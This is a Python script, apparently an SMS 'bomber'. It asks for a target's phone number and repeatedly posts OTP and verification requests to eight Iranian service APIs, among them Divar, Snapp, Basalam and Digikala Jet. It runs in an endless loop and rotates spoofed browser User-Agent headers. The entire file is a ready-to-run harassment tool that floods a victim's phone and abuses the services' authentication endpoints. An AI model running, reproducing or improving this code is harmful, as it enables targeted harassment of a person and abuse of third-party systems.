from requests import post
from requests.exceptions import ConnectionError
import time
import random
from colorama import Fore

class Bomber:

    heads = [
	{
		'User-Agent':"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Ubuntu Chromium/37.0.2062.94 Chrome/37.0.2062.94 Safari/537.36",
		'Accept' : '*/*'
	},

		{
		'User-Agent':"Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
		'Accept': '*/*'
		},

	{
		'User-Agent':"Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko",
		'Accept' : '*/*'
	},

		{
		'User-Agent':"Mozilla/5.0 (Windows NT 6.1; WOW64; rv:40.0) Gecko/20100101 Firefox/40.0",
		'Accept' : '*/*'
		},

	{
		'User-Agent':"Mozilla/5.0 (iPad; CPU OS 8_4_1 like Mac OS X) AppleWebKit/600.1.4 (KHTML, like Gecko) Version/8.0 Mobile/12H321 Safari/600.1.4",
		'Accept' : '*/*'
	},

		{
		'User-Agent':"Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
		'Accept' : '*/*'
		},

	{
		'User-Agent':"Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
		'Accept' : '*/*'
	},	

		{
		'User-Agent':"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/42.0.2311.135 Safari/537.36 Edge/12.10240",
		'Accept' : '*/*'
		},	
  
	{
		'User-Agent': "Mozilla/5.0 (X11; Linux x86_64; rv:34.0) Gecko/20100101 Firefox/34.0",
		'Accept' : '*/*'
	},

		{
		'User-Agent': "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1; WOW64; Trident/7.0; SLCC2; .NET CLR 2.0.50727; .NET CLR 3.5.30729; .NET CLR 3.0.30729; Media Center PC 6.0; .NET4.0C; .NET4.0E)",
		'Accept' : '*/*'
  		},
  
	{
		'User-Agent': "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10) AppleWebKit/600.1.25 (KHTML, like Gecko) Version/8.0 Safari/600.1.25",
		'Accept' : '*/*'
  	},
 
		{
		'User-Agent': "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_1) AppleWebKit/600.2.5 (KHTML, like Gecko) Version/8.0.2 Safari/600.2.5",
		'Accept' : '*/*'
  		},
	{
		'User-Agent': "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/43.0.2357.134 Safari/537.36",
		'Accept' : '*/*'
  	},
 
		{
		'User-Agent': "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_8_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
		'Accept' : '*/*'  	
    	},
  
	{
		'User-Agent': "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/31.0.1650.63 Safari/537.36",
		'Accept' : '*/*'
    },
 
		{
		'User-Agent': "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/44.0.2403.157 Safari/537.36",
		'Accept' : '*/*'
    	},
  
	{
		'User-Agent': "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_1) AppleWebKit/600.1.25 (KHTML, like Gecko) Version/8.0 Safari/600.1.25",
		'Accept' : '*/*',
    },
 
		{
		'User-Agent': "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.10; rv:39.0) Gecko/20100101 Firefox/39.0",
  		'Accept' : '*/*'
  		},
]
    def __init__(self, number, delay : int = 0.1):
        self.delay = delay
        self.services = {
        "divar": {
            "url": "https://api.divar.ir/v5/auth/authenticate",
            "json": {"phone": "0" + number}
        },
        "pinket": {
            "url": "https://pinket.com/api/cu/v2/phone-verification",
            "json": {"phoneNumber": "0" + number}
        },
        "snap":{
            "url": "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp",
            "json": {'cellphone': "098" + number}
        },
        "basalam": {
            "url": "https://auth.basalam.com/otp-request",
            "json": {"mobile": "0" + number}
        },
        "tikbam":{
            'url':'https://tikban.com/Account/LoginAndRegister',
            'json': {
                    "phoneNumberCode": "+98", 
                    "CellPhone": number, 
                    "CaptchaKey": "null", 
                    "JustMobilephone": number.lstrip("0")
                }
        },
        "Miare":{
            "url": 'https://www.miare.ir/api/otp/driver/request/',
            "json": {"phone_number": number}
        },
        "digikalajet": {
            "url": "https://api.digikalajet.ir/user/login-register/",
            "json": {"phone": "0" + number}
        },
        "jabama": {
            "url": "https://taraazws.jabama.com/api/v4/account/send-code",
            "json": {"mobile": "0" + number}
        }
    }
        
    def run(self):
        while True:
            try:
                for name, data in self.services.items():
                    response = post(data["url"], json=data["json"], headers=random.choice(self.heads))
                    print("[!]" , name.title(), f"{Fore.GREEN}Sent{Fore.RESET}!" if response.ok else f'{Fore.RED}Fail {response.status_code}{Fore.RESET}!')
                    time.sleep(self.delay)
            except ConnectionError:
                print(f"[!] Connection closed from server : {name}!")
            except KeyboardInterrupt:
                print("[!] Canceled!")
                return 0
            except EOFError:
                print('[!] Canceled!')
                return 0

if __name__=="__main__":
    number = input('[?] Enter the phone number (example 91222222222): ')
    delay = float(input('[?] Enter delay beetwen each send (example 0.1): '))
    
    if len(number) == 10:
        bomb = Bomber(number, delay)
        bomb.run()
    else:
        print("[!] Phone number is invalid!")